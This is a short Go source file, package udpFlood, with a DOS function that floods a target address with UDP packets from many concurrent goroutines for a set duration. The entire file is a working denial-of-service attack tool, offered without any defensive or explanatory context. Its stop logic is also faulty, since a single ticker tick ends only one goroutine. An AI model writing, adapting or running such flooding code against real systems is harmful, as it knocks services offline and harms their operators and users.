package udpFlood

import (
	"fmt"
	"net"
	"sync"
	"time"
)

func DOS(fullAddr string, threads int, duration int) error {
	buf := make([]byte, 6666)

	// run for 60 seconds
	ticker := time.NewTicker(time.Duration(duration) * time.Second)

	//Establish udp
	conn, err := net.Dial("udp", fullAddr)
	if err != nil {
		fmt.Println(err)
	} else {
		fmt.Printf("Flooding %s\n", fullAddr)
		wg := sync.WaitGroup{}
		for i := 0; i < threads; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				for {
					select {
					case <-ticker.C:
						return
					default:
						conn.Write(buf)
					}
				}
			}()
		}
		wg.Wait()
	}

	return nil
}
